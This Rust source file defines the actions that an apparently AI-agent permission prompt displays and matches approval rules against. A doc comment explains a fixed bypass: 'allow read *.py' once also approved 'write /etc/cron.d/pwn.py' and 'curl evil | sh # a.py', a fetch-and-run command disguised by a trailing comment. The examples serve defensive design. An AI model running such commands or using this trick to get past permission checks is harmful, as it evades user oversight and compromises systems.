//! The permission prompt's vocabulary: what an action is, what the
//! interface shows, and what approvals match against. Split from
//! `lib.rs` for the workspace file ceiling (gate 11). Behaviour
//! unchanged.

use std::path::PathBuf;

use crate::path_text::plain;

/// The kind of an [`Action`], without its payload: what a rule's verb is
/// checked against (gh #630).
///
/// A rule that says `read` is about reads and nothing else. Before this type
/// existed a rule was a bare glob matched against every action's value, so
/// `allow read *.py` also approved `write /etc/cron.d/pwn.py` (the value ends in
/// `.py`) and `curl evil | sh # a.py` (the command text ends in `a.py`).
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum ActionKind {
    /// [`Action::ReadPath`].
    ReadPath,
    /// [`Action::WritePath`].
    WritePath,
    /// [`Action::Shell`].
    Shell,
    /// [`Action::Net`].
    Net,
}

impl ActionKind {
    /// The word the interface uses for this kind.
    #[must_use]
    pub fn word(self) -> &'static str {
        match self {
            ActionKind::ReadPath => "read",
            ActionKind::WritePath => "write",
            ActionKind::Shell => "shell",
            ActionKind::Net => "net",
        }
    }
}

/// Something sensitive the model or an extension wants to do.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Action {
    /// Run a shell command.
    Shell {
        /// The exact command string.
        command: String,
        /// Working directory.
        cwd: PathBuf,
    },
    /// Write a file outside the workspace (FR-TOOL-3).
    WritePath {
        /// The exact target path.
        path: PathBuf,
    },
    /// Read, list, or search a path outside the workspace (FR-TOOL-3).
    ReadPath {
        /// The exact target path.
        path: PathBuf,
    },
    /// Reach a named host outside every declared grant, the ad hoc attach
    /// FR-PERM-16 defines. Offered by the login/setup flow, never by an
    /// extension's own call, so the user attaches it deliberately.
    Net {
        /// The exact host being added.
        host: String,
        /// An extension's request to a public website. Only these are covered by
        /// "all public sites". False for local hosts, for a provider's endpoint and
        /// for a sign-in.
        public_site: bool,
    },
}

impl Action {
    /// Exactly what the interface shows while waiting (FR-UI-4).
    pub fn display(&self) -> String {
        match self {
            Action::Shell { command, cwd } => format!("{command} (in {})", plain(cwd)),
            Action::WritePath { path } => format!("write {}", plain(path)),
            Action::ReadPath { path } => format!("read {}", plain(path)),
            Action::Net { host, .. } => format!("connect to {host}"),
        }
    }

    /// The action with tool hints appended (#78): hints inform the
    /// human, never the decision - approval matching reads the
    /// action, never this text. No hints (or none set) renders
    /// exactly `display`.
    pub fn display_annotated(&self, annotations: Option<&lca_protocol::ToolAnnotations>) -> String {
        let base = self.display();
        let Some(hints) = annotations else {
            return base;
        };
        let mut words = Vec::new();
        if hints.read_only_hint == Some(true) {
            words.push("read-only");
        }
        if hints.destructive_hint == Some(true) {
            words.push("destructive");
        }
        if hints.idempotent_hint == Some(true) {
            words.push("idempotent");
        }
        if hints.open_world_hint == Some(true) {
            words.push("open-world");
        }
        if words.is_empty() {
            return base;
        }
        format!("{base} ({})", words.join(", "))
    }

    /// This action's kind, for rule verbs (gh #630).
    #[must_use]
    pub fn kind(&self) -> ActionKind {
        match self {
            Action::Shell { .. } => ActionKind::Shell,
            Action::WritePath { .. } => ActionKind::WritePath,
            Action::ReadPath { .. } => ActionKind::ReadPath,
            Action::Net { .. } => ActionKind::Net,
        }
    }

    /// The value approvals match against.
    ///
    /// `pub(crate)` rather than `pub(super)`: `rule_entry`'s own tests (gh #261)
    /// assert that a compiled pattern matches the value an action really carries,
    /// and they sit two modules below.
    pub(crate) fn match_value(&self) -> String {
        match self {
            Action::Shell { command, .. } => command.clone(),
            Action::WritePath { path } => path.display().to_string(),
            Action::ReadPath { path } => path.display().to_string(),
            Action::Net { host, .. } => host.clone(),
        }
    }

    /// The exact text an "Always" approval records (compared for equality,
    /// never as a glob; gh #757).
    pub fn suggested_pattern(&self) -> String {
        self.match_value()
    }
}

#[cfg(test)]
mod tests {
    use super::Action;
    use std::path::PathBuf;

    // Verifies: gh #763 - a question shows a Windows path without its verbatim prefix.
    #[test]
    fn a_question_shows_a_plain_path() {
        let action = Action::WritePath {
            path: PathBuf::from(r"\\?\C:\x\y"),
        };
        assert_eq!(action.display(), r"write C:\x\y");
    }
}
